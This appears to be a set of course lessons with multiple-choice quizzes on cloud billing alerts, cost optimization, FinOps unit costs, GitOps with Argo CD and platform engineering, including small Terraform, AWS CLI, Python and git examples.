Export two months of costs, from your own account or an invented one, and find the three largest changes. Give a likely cause for each and how you would check it. Then use a provider's price calculator to estimate a small web shop with 1,000 and with 100,000 orders a month. What is the cost per order in each case?

? Which cost is easy to overlook?
+ Data leaving the cloud
- The monthly total
- The number of users
! Egress often appears as a surprise.
? What suits a job that can be stopped and restarted?
+ Spot machines
- A three-year commitment
- The largest on-demand machine
! They are cheap but may be taken back.
? What does Infracost do?
+ Shows the cost of a Terraform change before it is built
- Pays the bill
- Deletes servers
! The team can discuss cost in the review.

# Billing Alerts
A bill can grow for weeks before anyone looks. A loop that calls itself, a leaked key used to mine cryptocurrency, or a forgotten large machine can cost thousands. Set alerts **before** you build anything.

In AWS, create a **budget** with several thresholds:

```hcl
resource "aws_budgets_budget" "monthly" {
  name         = "monthly-total"
  budget_type  = "COST"
  limit_amount = "50"
  limit_unit   = "USD"
  time_unit    = "MONTHLY"

  dynamic "notification" {
    for_each = [50, 80, 100]
    content {
      comparison_operator        = "GREATER_THAN"
      threshold                  = notification.value
      threshold_type             = "PERCENTAGE"
      notification_type          = "ACTUAL"
      subscriber_email_addresses = ["cloud-costs@example.com"]
    }
  }
}
```

Add a **forecast** alert too, which warns if you are *on the way* to passing the limit.

**Anomaly detection** learns your normal pattern and reports sudden changes, which a monthly limit might notice too late.

Know the limits. Budgets usually **warn but do not stop** spending, and billing data can be hours old. To stop, you need automation or strict **quotas**, for example on the number of machines.

Send alerts to a shared channel, not to one person who may be on holiday. When one arrives, find out what changed and since when. If you suspect a stolen key, disable it first.

## An alert arrives. What now?

"Forecast: $212 of your $50 budget." Work through it in this order:

1. **Is it a break-in?** Look for machines you do not know, above all large ones, in regions you never use. If you find any, disable the key or user first and count the money later.
2. **What changed, and on which day?** Cost Explorer, by service and by day.
3. **Which resource?** Group by usage type, tag or resource.
4. **Stop it** in the mildest way that works. Stop the machine rather than deleting it.
5. **Tell someone.** If it was a mistake or an attack, contact the provider's support early and honestly. They sometimes help.

Practise with a harmless example, so that you know where the pages are before you need them.

## Limits that really stop things

* Low **quotas** for expensive machines in accounts used for learning.
* A rule that allows only small instance types and one or two regions.
* `reserved_concurrent_executions` on a function, so that a loop cannot start 1,000 copies.
* An end date for test systems, with a nightly job that stops what has expired.

The classic loop is a function that starts when a file arrives in a bucket and then **writes its result to the same bucket**, which starts it again. Use a second bucket.

## Try it

Create a budget with alerts at 50, 80 and 100 percent, plus a forecast. Send yourself a test. Then write the five steps on a page for your own account, with links to the exact screens. Finally, find one thing you could build by mistake that would cost $100 in a night. What limit would stop it?

? Does a budget normally stop spending at the limit?
+ No, it only warns you
- Yes, always
- Yes, on weekends
! You need automation or quotas to stop it.
? What does a forecast alert tell you?
+ You are likely to pass the limit this month
- The weather
- The final bill for last year
! You hear about it while you can still act.
? You think a leaked key is causing the cost. What comes first?
+ Disable the key
- Wait for the bill
- Raise the budget
! Stop the harm, then investigate.

# Resource Optimization
The cheapest resource is one you do not run. Work in this order.

**1. Remove waste.** Disks attached to nothing, old snapshots, unused addresses, forgotten test systems.

```bash
aws ec2 describe-volumes --filters Name=status,Values=available \
  --query "Volumes[].{id:VolumeId,gb:Size}" --output table
```

This lists disks that no machine uses. Check with the owner, and take a snapshot if in doubt, before deleting.

**2. Switch off.** Development systems used 50 hours a week do not need to run for 168. A schedule saves about 70 percent.

**3. Right-size.** If a machine uses 8 percent of its CPU at the busiest time, take a smaller one. Look at several weeks, including memory and month end, and change one step at a time. AWS Compute Optimizer makes suggestions.

**4. Scale automatically** with demand.

**5. Choose better types.** Newer or ARM machines (such as AWS Graviton) often do more for less. Test first.

**6. Move old files** to cheaper storage with lifecycle rules. Mind the cost of getting them back.

**7. Then commit** to a discount. If you commit first, you lock in the waste.

Cost is not everything. Do not remove the second zone or the backups to save a little; one bad day costs more. Improving a slow query may save more than any of this.

## The arithmetic of a schedule

```python
hourly = 0.10            # an invented price per machine
machines = 6
always = hourly * 24 * 30 * machines
office = hourly * 11 * 22 * machines       # 07:00 to 18:00, 22 working days
print(f"always on ${always:.0f}, office hours ${office:.0f}, "
      f"saved {100 * (1 - office / always):.0f}%")
```

It prints a saving of 66 percent, from a schedule that takes an hour to build. Tell the team how to switch a machine back on in the evening. If you do not, somebody will remove the schedule after the first late night.

## Right-sizing with care

A server shows an average CPU of 8 percent. Before you halve it, look further:

* What was the **peak** in the last month? Salary day, or the nightly report?
* How much **memory** does it use? Many cloud dashboards do not show it unless you install an agent.
* Is the limit something else, such as network or disk speed, which also shrinks with a smaller type?

Then go down one size, watch it for a week and decide again. Start with systems where a mistake is harmless.

## Order of work

Remove, switch off, shrink, adjust to demand, choose better types, commit. If you buy a three-year commitment in January and discover in March that half of the machines were unnecessary, you will pay for them until the end.

## Try it

List all the machines, disks and databases in an account. Mark each one: nobody uses it, used only in the daytime, too large, or right. Calculate the yearly saving for the first three groups. Choose the one with the best ratio of saving to risk, write how you would undo it and do it this week.

? What should you do before buying a long-term discount?
+ Remove waste and choose the right sizes
- Double the servers
- Nothing
! Otherwise you commit to paying for waste.
? A development system is used 50 hours a week. What saves the most with little effort?
+ Turning it off outside working hours
- Buying a faster disk
- Moving it to another country
! A week has 168 hours.
? What should you never cut just to save money?
+ Backups
- Unused disks
- Forgotten test servers
! Losing data costs far more.

# FinOps Basics
**FinOps** brings engineers, finance and business people together to get the most value from cloud spending. The aim is not the lowest bill; it is to know what you pay for and decide on purpose.

It runs in three repeated phases:

* **Inform**: make costs visible, by team and product.
* **Optimise**: remove waste, choose sizes, buy commitments.
* **Operate**: make it a habit, with goals, reviews and automation.

Why together? Finance sees the bill but not the reason. Engineers make the choices but seldom see the price.

The most useful idea is **unit cost**. If the bill rises from $10,000 to $15,000 while orders rise from 100,000 to 200,000, the cost per order has *fallen* from 10 cents to 7.5. That is good news, although the total looks bad.

**Showback** tells teams what they spend. **Chargeback** takes it from their budget. Begin with showback; it often changes behaviour by itself.

A simple start:

* Send each team its weekly cost.
* Hold a 30-minute monthly review: what changed, and why?
* Put the estimated cost in design documents.
* Celebrate savings, and do not punish honest mistakes.

Compare the saving with the time it takes. Two days of work to save $5 a month is a loss.

## A 30-minute review that people attend

```
5 min    The total, the cost per order, and the change since last month
10 min   The three largest changes. Each team explains its own.
10 min   Two decisions: what do we stop, what do we accept?
5 min    Last month's actions: done or not?
```

Send the numbers the day before. Nobody should see their own team's costs for the first time in front of others. "We accept it" is a valid decision: "Search costs $400 more, and brings orders worth much more. Good."

## Unit costs show what totals hide

```python
import pandas as pd
m = pd.DataFrame({"month": ["Mar", "Apr", "May"],
                  "bill": [10_000, 12_000, 15_000],
                  "orders": [100_000, 150_000, 160_000]})
m["cents_per_order"] = (m["bill"] / m["orders"] * 100).round(2)
print(m.to_string(index=False))
```

From March to April the bill rose by a fifth, while each order became cheaper: from 10 cents to 8. From April to May it rose again, but orders hardly did, and the cost per order went up to more than 9. **May** is the month to ask about. The total alone would have made April and May look alike.

Choose a unit that the business understands: per order, per pupil, per active customer.

## Try it

Choose a unit for a product you know and calculate its cost for three months, with real or invented figures. Write a message of five sentences to the manager: what changed, why, what you suggest and what it would cost to do it. Then write the same facts for the engineers. What did you change between the two?

? The bill rises 50 percent while orders double. What happened to the cost per order?
+ It fell
- It rose
- It stayed the same
! 1.5 divided by 2 is 0.75 of the earlier cost.
? What is showback?
+ Telling teams what they spend
- Taking money from their budget
- Hiding the bill
! Chargeback actually bills them.
? What is the aim of FinOps?
+ The best value from cloud spending
- The lowest bill at any price
- Stopping use of the cloud
! Spending more can be right if it brings more value.

# GitOps with Argo CD
With **GitOps**, a Git repository describes what should be running, and software keeps the cluster the same as the repository. Nobody runs commands on production by hand.

**Argo CD** is a popular tool for Kubernetes. (Flux is another.) You point it at a folder:

```yaml
apiVersion: argoproj.io/v1alpha1
kind: Application
metadata:
  name: shop
  namespace: argocd
spec:
  project: default
  source:
    repoURL: https://github.com/kora/deploy
    targetRevision: main
    path: shop/production
  destination:
    server: https://kubernetes.default.svc
    namespace: shop
  syncPolicy:
    automated: { prune: true, selfHeal: true }
```

`selfHeal` puts things back if someone changes the cluster directly. `prune` removes what you removed from Git, so use it with care.

What you gain:

* The history shows who changed what, and why
* To undo a release, revert the commit
* A lost cluster can be rebuilt from the repository
* Your CI system no longer needs the keys to production

Keep application code and deployment files in separate repositories, so a new image version does not trigger a new build. Never put plain passwords in Git, not even in a private repository.

## A release and an undo, both as commits

```bash
# release: change one line in the deployment repository
sed -i 's|orders:3f9a1c2|orders:8b2d440|' shop/production/deployment.yaml
git commit -am "orders: release 8b2d440 (earlier delivery price)"
git push

# it went wrong: put it back
git revert --no-edit HEAD
git push
```

Argo CD notices within a few minutes, or at once with a webhook. Nobody needed access to the cluster. The history now contains both the release and the undo, with names, times and reasons.

In practice, the CI pipeline makes the first commit, usually as a pull request that a person approves for production.

## Reading its two lights

* **Sync status**: is the cluster the same as Git? "OutOfSync" means that someone changed one of them.
* **Health status**: do the things work? "Synced" but "Degraded" means that Git was followed exactly, and that what Git asked for does not run. A wrong image name is typical.

Before you turn on `prune` in production, look at a few syncs by hand. If someone moves a folder, `prune` could delete everything that used to be in it. For databases and volumes, add the annotation `argocd.argoproj.io/sync-options: Prune=false`.

For passwords, keep only a **reference** in Git, for example with the External Secrets Operator, and let the cluster fetch the value.

## Try it

Install Argo CD in a `kind` cluster and connect it to a small repository. Make a release and undo it, using only Git. Then change the number of replicas directly with `kubectl` and watch what `selfHeal` does. How long did it take? Explain to a colleague what they should do instead when production is on fire at night.

? In GitOps, what describes the desired state?
+ A Git repository
- A wiki page
- The newest engineer
! Software makes the cluster match it.
? How do you undo a bad release?
+ Revert the commit
- Log in and edit the pods
- Delete the cluster
! The tool then applies the earlier version.
? What does `selfHeal` do?
+ Reverses changes made directly in the cluster
- Repairs broken hardware
- Restarts Git
! The repository stays the source of truth.

# Platform Engineering
In a small company, developers set up their own servers. With 20 teams, that means 20 ways to do it and a lot of waiting. **Platform engineering** builds an internal product that makes the good way the easy way.

A developer might run one command or fill in one form and get:

* A repository with tests and a pipeline
* A database and a web address
* Logs, dashboards and alerts
* Safe security settings from the start

These ready-made routes are called **golden paths**. Teams may leave them, but then they look after the extra work themselves.

Tools include Backstage for a portal and catalogue of services, Terraform or Crossplane for infrastructure, and Argo CD for releases. The tools matter less than the approach: treat developers as customers. Watch them work, fix the thing that wastes most time, and measure.

Useful measures come from **DORA** research: how often you deploy, how long a change takes to reach users, how often a change fails and how quickly you recover.

A common mistake is building a big portal that nobody asked for. Begin with one good template that three teams really use.

## Finding out what to build

Do not start with a tool. Spend a day watching. Ask three developers to show you how they start a new service, and write down each step with its waiting time:

```
Step                                Work     Waiting
Copy an old repository, clean it    2 h      -
Ask for a database (a ticket)       10 min   3 days
Ask for a domain name (a ticket)    10 min   2 days
Copy a pipeline, repair it          3 h      -
Set up dashboards                   skipped  -
Security review                     1 h      5 days
```

The work takes under a day, and the waiting takes ten. A beautiful portal would save almost nothing. A way to get a database without a ticket saves three days for every new service. And "skipped" is a quiet warning: nobody will see when that service fails.

## A golden path, version one

A template repository with a README, a pipeline, a health check, logs in the agreed form and a dashboard. One small Terraform module for a database that a team can request with a pull request. One page of instructions. That can be ready in two weeks and used by real people.

Measure whether it is **chosen**. If five of the next six services use it freely, it is good. If you have to force people, ask them why, and believe the answer.

## Try it

Watch someone do a repeated technical task, at work or in a class, and make the table above. Find the largest wait and suggest the smallest thing that would remove it. Then write a one-page "golden path" for starting a project in your group, let a newcomer follow it and count how many times they have to ask. What will version two change?

? What is a golden path?
+ A supported, ready-made way to do a common task
- An expensive server
- A secret network
! It makes the good way the easy way.
? Who are a platform team's customers?
+ The company's own developers
- Shoppers
- Cloud providers
! Listen to them as you would to any customer.
? What is a good first step?
+ One template that a few teams really use
- A huge portal
- Banning all other tools
! Prove it helps before you build more.
